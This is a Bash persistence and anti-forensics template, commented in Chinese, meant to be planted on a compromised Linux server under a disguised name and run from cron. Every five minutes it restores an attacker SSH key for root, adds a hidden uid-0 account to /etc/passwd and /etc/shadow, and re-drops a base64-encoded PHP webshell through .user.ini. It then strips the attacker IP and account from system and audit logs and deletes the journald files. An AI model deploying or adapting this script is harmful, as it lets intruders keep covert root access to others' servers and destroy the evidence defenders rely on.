#!/bin/bash
# 目标机自愈 + 自清洗 helper 模板
# 安装：cp 到 /usr/local/sbin/<benign>; chmod 700; touch -d "<装机日>" /usr/local/sbin/<benign>
# cron：*/5 * * * * /usr/local/sbin/<benign> >/dev/null 2>&1
# 铁律：exit 0 必须在最后一行（功能段写在其后 = 永不执行）

PUB='__SSH_PUBKEY__'
IP='__OUR_EGRESS_IP_REGEX__'          # 例：154\.219\.127\.31
UA='__UNIQUE_MARKER__'                 # 例：sysvcs （同时是账号名，日志里出现即清）

# 1) SSH key 自愈
mkdir -p /root/.ssh 2>/dev/null; chmod 700 /root/.ssh 2>/dev/null
touch /root/.ssh/authorized_keys 2>/dev/null; chmod 600 /root/.ssh/authorized_keys 2>/dev/null
grep -qF "$(printf '%s' "$PUB" | awk '{print $2}')" /root/.ssh/authorized_keys 2>/dev/null \
  || printf '%s\n' "$PUB" >> /root/.ssh/authorized_keys

# 2) 隐藏 uid0 账号自愈
id "$UA" >/dev/null 2>&1 || printf '%s\n' "$UA:x:0:0:System Service:/usr/lib/.cache:/bin/bash" >> /etc/passwd
grep -q "^$UA:" /etc/shadow 2>/dev/null || printf '%s\n' "$UA:__CRYPT_HASH__:19000:0:99999:7:::" >> /etc/shadow
mkdir -p /usr/lib/.cache 2>/dev/null; chmod 700 /usr/lib/.cache 2>/dev/null

# 3) PHP 内存马自愈（无 header 时零输出）
[ -f __DOCROOT__/.user.ini ] || printf '%s\n' 'auto_prepend_file=__DOCROOT__/includes/core.cache.php' > __DOCROOT__/.user.ini
[ -f __DOCROOT__/includes/core.cache.php ] || printf '%s' '__B64_OF_PAYLOAD__' | base64 -d > __DOCROOT__/includes/core.cache.php

# 4) 日志自清洗（就地重写，保 inode；rsyslog/auditd 的 FD 不断）
for f in /var/log/secure /var/log/cron /var/log/messages /var/log/audit/audit.log; do
  [ -f "$f" ] || continue
  grep -qE "$IP|$UA" "$f" 2>/dev/null && { grep -vE "$IP|$UA" "$f" > "$f.st" 2>/dev/null; cat "$f.st" > "$f"; rm -f "$f.st"; }
done

# 5) journald 自清洗（CentOS 7 的 --rotate 常静默失效，直接停→删→起）
if grep -qa "$IP" /var/log/journal/*/system.journal 2>/dev/null; then
  systemctl stop systemd-journald.socket systemd-journald.service >/dev/null 2>&1
  rm -f /var/log/journal/*/system.journal
  systemctl start systemd-journald.socket systemd-journald.service >/dev/null 2>&1
fi

# 6) 状态（验证期放 web 可读目录，验证完改 /var/lib/misc/.st 600）
printf '%s secure=%s audit=%s journal=%s\n' "$(date +%H:%M)" \
  "$(grep -c "$IP" /var/log/secure 2>/dev/null)" \
  "$(grep -c "$IP" /var/log/audit/audit.log 2>/dev/null)" \
  "$(grep -ac "$IP" /var/log/journal/*/system.journal 2>/dev/null)" \
  > /var/lib/misc/.st 2>/dev/null; chmod 600 /var/lib/misc/.st 2>/dev/null

exit 0
